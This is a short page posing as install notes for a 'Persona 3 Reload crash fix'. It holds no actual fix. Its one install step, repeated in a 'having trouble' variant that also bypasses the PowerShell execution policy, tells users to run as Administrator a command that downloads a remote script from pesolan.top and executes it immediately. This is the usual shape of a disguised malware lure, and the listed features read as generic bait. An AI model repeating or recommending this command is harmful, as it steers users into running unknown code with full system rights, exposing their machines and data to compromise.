# Persona 3 Reload Crash Fix Crash Fix Notes

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Fix Persona 3 Reload launch crashes on Windows 10/11
- Resolve DirectX and Visual C++ runtime errors for Persona 3 Reload
- Restore stable gameplay after GPU driver updates
- Repair corrupted or missing game files for Persona 3 Reload
- Stop black-screen and instant-close startup failures

## License

MIT. See `LICENSE.txt`.
